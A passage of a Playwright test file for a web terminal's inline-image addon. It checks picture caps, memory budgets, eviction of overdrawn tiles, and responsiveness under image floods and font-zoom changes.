  const tiny = fx.png(1, 1);
  const across = Math.min(g.cols, 20);
  await feed(page, id, "\u001b[2J\u001b[H");
  // 255 pictures of one cell each, every one at its own cell (rows 1..13, columns 1..20), in five writes
  for (let from = 0; from < 255; from += 51) {
    let text = "";
    for (let k = from; k < Math.min(from + 51, 255); k++) text += `\u001b[${1 + Math.floor(k / across)};${1 + (k % across)}H${fx.iipCells(tiny, 1, 1)}`;
    await feed(page, id, text);
  }
  await markBottom(page, id, g.rows);
  // the control: the addon holds them all
  await expect.poll(async () => (await stats(page, id)).pictures, { timeout: READY }).toBeGreaterThanOrEqual(250);
  const before = await heapUsed(page);
  // one picture of 2999 x 2000 px (just under 6 Mpx), drawn to the pane's width over all of those cells
  const big = fx.png(2999, 2000, fx.BLUE);
  await feed(page, id, `\u001b[1;1H${fx.iipPx(big, Math.floor(g.paneW), Math.floor((g.rows - 1) * g.cellH))}`);
  await markBottom(page, id, g.rows);
  // the addon deleted the tiles that were drawn over, and what it keeps is under the terminal budget
  await expect.poll(async () => (await stats(page, id)).pictures, { timeout: READY }).toBeLessThanOrEqual(10);
  expect((await stats(page, id)).pictures).toBeGreaterThan(0); // the big one is there
  expect((await stats(page, id)).usage).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  // operations that run the budget finish and the page answers: the picture key opens the view, then a new picture is drawn
  await page.locator(`[data-pane="${id}"] .xterm-helper-textarea`).focus();
  await page.keyboard.press(await pictureKey(page));
  await expect(view(page)).toBeVisible({ timeout: READY });
  await page.keyboard.press("Escape");
  await expect(view(page)).toHaveCount(0);
  await feed(page, id, `\u001b[${g.rows - 2};1H${fx.iipCells(small, 4, 2)}`);
  await markBottom(page, id, g.rows);
  expect(await responsive(page)).toBeLessThan(2000);
  expect((await stats(page, id)).usage).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  // process memory: only where Chromium reports it (the JS heap; the canvases are not in it, so this is a coarse bound)
  const after = await heapUsed(page);
  if (before !== null && after !== null) expect(after - before).toBeLessThan(512 * fx.MiB);
  else test.info().annotations.push({ type: "not asserted", description: "performance.memory is not available" });
});

test("pictures whose anchor cells are overwritten stay under 64 MiB in the addon after a cell-size change and the next budget run", async ({ page }) => {
  test.setTimeout(300_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const h = Math.round(26.5 * g.cellH);
  const w = Math.min(h, Math.floor(g.paneW) - 8);
  const rows = Math.ceil(h / g.cellH);
  expect(g.rows, "the pane has too few rows for a 27-row picture").toBeGreaterThan(rows + 3);
  const n = Math.ceil((50 * fx.MiB) / (w * h * 4)); // about 50 MiB of pictures, under the 64 MiB budget
  // each picture, then a space over its top-left cell (the anchor), in the same write
  for (let k = 0; k < n; k++) {
    await feed(page, id, `${fx.iipPx(small, w, h)}\u001b[${rows - 1}A \u001b[${rows - 1}B\r\n~a${k}~`);
    await expect(rowsOf(page, id)).toContainText(`~a${k}~`, { timeout: READY });
  }
  // the control: the addon holds a large part of it
  await expect.poll(async () => (await stats(page, id)).usage, { timeout: READY }).toBeGreaterThan(10 * fx.MiB);
  // the cell size changes: zoom in (the font size is the cell size)
  const zoom = (await isMac(page)) ? "Meta+=" : "Control+=";
  await page.locator(`[data-pane="${id}"] .xterm-helper-textarea`).focus();
  for (let i = 0; i < 3; i++) await page.keyboard.press(zoom);
  await expect.poll(async () => (await grid(page, id)).cellW, { timeout: READY }).toBeGreaterThan(g.cellW);
  // Right after: the addon rescales its pictures inside one render, so only the looser bound holds (twice the budget).
  expect((await stats(page, id)).usage).toBeLessThanOrEqual(2 * fx.TERMINAL_LIMIT);
  // After the next render and budget run (a new write and a tiny picture): the budget holds
  const g2 = await grid(page, id);
  await feed(page, id, `\u001b[${g2.rows};1H${fx.iipCells(small, 2, 1)}`);
  await markBottom(page, id, g2.rows);
  await expect.poll(async () => (await stats(page, id)).usage, { timeout: READY }).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  expect(await total(page, id)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
});

test("a flood of 400 tiny pictures leaves at most 256 in the addon and shows a notice for the surplus", async ({ page }) => {
  test.setTimeout(180_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const pane = page.locator(`[data-pane="${id}"]`);
  const tiny = fx.png(1, 1);
  // in the full-screen screen the notice is a tile over the pane (the normal screen would scroll it away); 400 cells, each its own picture
  await feed(page, id, "\u001b[?1049h\u001b[2J\u001b[H");
  for (let from = 0; from < 400; from += 50) {
    let text = "";
    for (let k = from; k < from + 50; k++) text += `\u001b[${1 + Math.floor(k / g.cols)};${1 + (k % g.cols)}H${fx.iipCells(tiny, 1, 1)}`;
    await feed(page, id, text);
  }
  await markBottom(page, id, g.rows);
  // what the addon keeps is capped; it did draw (the control), and the app's own count agrees
  await expect.poll(async () => (await stats(page, id)).pictures, { timeout: READY }).toBeGreaterThan(0);
  expect((await stats(page, id)).pictures).toBeLessThanOrEqual(256);
  expect(await heldCount(page, id)).toBeLessThanOrEqual(256);
  // the surplus is refused (not evicted) and says so once: the "too many" tile
  await expect(pane.getByText("[quá nhiều ảnh trong terminal: không hiện thêm]", { exact: true })).toHaveCount(1, { timeout: READY });
  // and it stays capped after another picture arrives
  await feed(page, id, `\u001b[${g.rows - 1};1H${fx.iipCells(tiny, 1, 1)}`);
  await markBottom(page, id, g.rows);
  expect((await stats(page, id)).pictures).toBeLessThanOrEqual(256);
});

// Hardening, second round: refusals and repeats must not freeze the app (written from the contract; the tooMany line is written once per batch).

test("tens of thousands of refused pictures do not freeze the app and leave at most a few tooMany lines and 64 notice tiles", async ({ page }) => {
  test.setTimeout(180_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const pane = page.locator(`[data-pane="${id}"]`);
  const tiny = fx.png(1, 1);
  // the full-screen screen: a notice is a tile over the pane, not a line that scrolls away
  await feed(page, id, "\u001b[?1049h\u001b[2J\u001b[H");
  // (1) 256 pictures of one cell each, every one at its own cell: the terminal is at its picture cap
  for (let from = 0; from < 256; from += 64) {
    let text = "";
    for (let k = from; k < from + 64; k++) text += `\u001b[${1 + Math.floor(k / g.cols)};${1 + (k % g.cols)}H${fx.iipCells(tiny, 1, 1)}`;
    await feed(page, id, text);
  }
  await markBottom(page, id, g.rows);
  await expect.poll(async () => (await stats(page, id)).pictures, { timeout: READY }).toBeGreaterThanOrEqual(250);
  // (2) about 38 000 pictures with no size= (each is refused for noSize), then (3) about 38 000 valid ones past the cap (refused as too many)
  const at = `\u001b[${g.rows - 2};1H`;
  await feedStream(page, id, { head: at, fill: fx.iip(tiny, { size: null, width: 1, height: 1, preserveAspectRatio: 0 }), count: 38_000, tail: "" }, 1000);
  await feedStream(page, id, { head: at, fill: fx.iipCells(tiny, 1, 1), count: 38_000, tail: "" }, 1000);
  const t0 = Date.now();
  await markBottom(page, id, g.rows, 20_000); // the app parsed all of it and shows the mark within 20 s
  expect(Date.now() - t0).toBeLessThan(20_000);
  expect(await responsive(page)).toBeLessThan(2000);
  // what the addon holds is still capped, the surplus said so only a few times, and the strip holds at most its cap of notices
  expect((await stats(page, id)).pictures).toBeLessThanOrEqual(256);
  const tooMany = await pane.getByText("[quá nhiều ảnh trong terminal: không hiện thêm]", { exact: true }).count();
  const tiles = await pane.getByRole("button", { name: "Đóng thông báo" }).count();
  // (not asserted: at least one tooMany. After 38 000 noSize notices the notice queue is full and the later "too many" notice is dropped; the 400-picture flood test above holds that positive control.)
  expect(tooMany).toBeLessThanOrEqual(2);
  expect(tiles, "the refusals did show a notice (not a vacuous pass)").toBeGreaterThanOrEqual(1);
  expect(tiles).toBeLessThanOrEqual(64);
  // and the terminal still works: text shows, the feature answers (a refusal is still a refusal)
  await markBottom(page, id, g.rows, 20_000);
});

test("2000 one-cell pictures repeated at one cell leave the addon few pictures, the app responsive, and the next normal picture draws", async ({ page }) => {
  test.setTimeout(180_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const tiny = fx.png(1, 1);
  await feed(page, id, "\u001b[2J\u001b[H");
  await feedStream(page, id, { head: "", fill: `\u001b[3;5H${fx.iipCells(tiny, 1, 1)}`, count: 2000, tail: "" }, 500);
  await markBottom(page, id, g.rows, 60_000);
  // each one covered the one before it: the addon keeps a handful at most, and the page answers
  expect((await stats(page, id)).pictures).toBeLessThanOrEqual(10);
  expect((await stats(page, id)).usage).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  expect(await responsive(page)).toBeLessThan(2000);
  // a normal picture (red, 10 x 4 cells) still draws, at its own place
  await feed(page, id, `\u001b[8;1H${fx.iipCells(fx.png(2, 2, fx.RED), 10, 4)}`);
  await markBottom(page, id, g.rows);
  const cell = { c0: 0, r0: 7, c1: 10, r1: 11 };
  await expect.poll(() => layer(page, id, g, cell).then((l) => l.inside), { timeout: READY }).toBeGreaterThan(10 * g.cellW * 4 * g.cellH * 0.9);
});

test("a font zoom does not let the addon hold more than the budget in the frame after the zoom", async ({ page }) => {
  test.setTimeout(300_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const h = Math.round(26.5 * g.cellH);
  const w = Math.min(h, Math.floor(g.paneW) - 8);
  const n = Math.ceil((60 * fx.MiB) / (w * h * 4)); // about 60 MiB of pictures: under the budget, and over it once every cell is 16% bigger
  for (let k = 0; k < n; k++) {
    await feed(page, id, `${fx.iipPx(small, w, h)}\r\n~z${k}~`);
    await expect(rowsOf(page, id)).toContainText(`~z${k}~`, { timeout: READY });
  }
  await expect.poll(async () => (await stats(page, id)).usage, { timeout: READY }).toBeGreaterThan(40 * fx.MiB); // the control
  // A sampler in the page reads the addon's usage in every frame from here on, so a spike inside one render is seen in the next frame;
  // the polls below read only between frames. (A spike that is gone before the next frame callback cannot be seen by any test.)
  await page.evaluate((t) => {
    const w = window as any;
    w.__maxUsage = 0;
    const tick = () => {
      w.__maxUsage = Math.max(w.__maxUsage, (w.__ikeTermImages.addon(t)?.usage ?? 0) * 1e6);
      requestAnimationFrame(tick);
    };
    requestAnimationFrame(tick);
  }, id);
  const zoom = (await isMac(page)) ? "Meta+=" : "Control+=";
  await page.locator(`[data-pane="${id}"] .xterm-helper-textarea`).focus();
  let cellW = (await grid(page, id)).cellW;
  for (let i = 0; i < 3; i++) {
    await page.keyboard.press(zoom);
    await expect.poll(async () => (await grid(page, id)).cellW, { timeout: READY }).toBeGreaterThan(cellW);
    cellW = (await grid(page, id)).cellW;
    expect((await stats(page, id)).usage).toBeLessThanOrEqual(fx.TERMINAL_LIMIT); // right after each zoom
  }
  // two more frames, then the highest value any frame saw
  await page.evaluate(() => new Promise<void>((done) => requestAnimationFrame(() => requestAnimationFrame(() => done()))));
  expect(await page.evaluate(() => (window as any).__maxUsage as number)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
});

/** From now on, the highest addon usage any frame saw (bytes) is kept in `window.__maxUsage`. */
const sampleUsage = (page: Page, id: string) =>
  page.evaluate((t) => {
    const w = window as any;
    w.__maxUsage = 0;
    const tick = () => {
      w.__maxUsage = Math.max(w.__maxUsage, (w.__ikeTermImages.addon(t)?.usage ?? 0) * 1e6);
      requestAnimationFrame(tick);
    };
    requestAnimationFrame(tick);
  }, id);
const maxUsage = (page: Page) => page.evaluate(() => (window as any).__maxUsage as number);
const fontSize = (page: Page) => page.evaluate(() => Number(localStorage.getItem("iketerm.fontSize") ?? 13));
/** About `mib` MiB of pictures of 27 rows each, one per write; resolves when they are all parsed. */
async function fillPictures(page: Page, id: string, mib: number) {
  const g = await grid(page, id);
  const h = Math.round(26.5 * g.cellH);
  const w = Math.min(h, Math.floor(g.paneW) - 8);
  const n = Math.ceil((mib * fx.MiB) / (w * h * 4));
  for (let k = 0; k < n; k++) {
    await feed(page, id, `${fx.iipPx(small, w, h)}\r\n~f${k}~`);
    await expect(rowsOf(page, id)).toContainText(`~f${k}~`, { timeout: READY });
  }
}

test("a tab hidden while the font is zoomed in does not let its addon pass 192 MiB when it is shown", async ({ page }) => {
  test.setTimeout(300_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await fillPictures(page, id, 60); // under the 64 MiB budget at the small font
  await expect.poll(async () => (await stats(page, id)).usage, { timeout: READY }).toBeGreaterThan(40 * fx.MiB); // the control
  // a second tab hides the first: it is not rendered while the font grows from 13 to 20 (a rescale of 2.4 times the area)
  const second = await newShellTab(page, 1);
  await expect(page.locator(`[data-pane="${id}"]`)).toBeHidden();
  await sampleUsage(page, id);
  const zoom = (await isMac(page)) ? "Meta+=" : "Control+=";
  await page.locator(`[data-pane="${second}"] .xterm-helper-textarea`).focus();
  for (let size = 14; size <= 20; size++) {
    await page.keyboard.press(zoom);
    await expect.poll(() => fontSize(page), { timeout: READY }).toBe(size);
  }
  expect((await stats(page, id)).usage).toBeLessThanOrEqual(fx.APP_LIMIT); // still hidden: nothing was rendered
  // shown: its first render rescales every picture
  await showFirstTab(page, id);
  await expect.poll(async () => (await grid(page, id)).cellW, { timeout: READY }).toBeGreaterThan(g.cellW);
  await page.evaluate(() => new Promise<void>((done) => requestAnimationFrame(() => requestAnimationFrame(() => done()))));
  expect((await stats(page, id)).usage).toBeLessThanOrEqual(fx.APP_LIMIT);
  const seen = await maxUsage(page);
  test.info().annotations.push({ type: "highest addon usage a frame saw (bytes)", description: String(seen) });
  expect(seen).toBeLessThanOrEqual(fx.APP_LIMIT);
  expect(await total(page, id)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
});

test("zooming in, resetting and zooming out never lets the addon hold more than the budget", async ({ page }) => {
  test.setTimeout(300_000);
  await boot(page);
  const id = await spawnedId(page);
  await fillPictures(page, id, 60);
  await expect.poll(async () => (await stats(page, id)).usage, { timeout: READY }).toBeGreaterThan(40 * fx.MiB);
  await sampleUsage(page, id);
  const key = (await isMac(page)) ? "Meta" : "Control";
  await page.locator(`[data-pane="${id}"] .xterm-helper-textarea`).focus();
  // up three steps, reset to the default (13), down two steps (smaller cells, never more bytes), up one again
  const steps: [string, number][] = [
    [`${key}+=`, 14],
    [`${key}+=`, 15],
    [`${key}+=`, 16],
    [`${key}+0`, 13],
    [`${key}+-`, 12],
    [`${key}+-`, 11],
    [`${key}+=`, 12],
  ];
  for (const [press, size] of steps) {
    await page.keyboard.press(press);
    await expect.poll(() => fontSize(page), { timeout: READY }).toBe(size);
    await page.evaluate(() => new Promise<void>((done) => requestAnimationFrame(() => requestAnimationFrame(() => done()))));
    expect((await stats(page, id)).usage, `after font ${size}`).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  }
  expect(await maxUsage(page)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
});
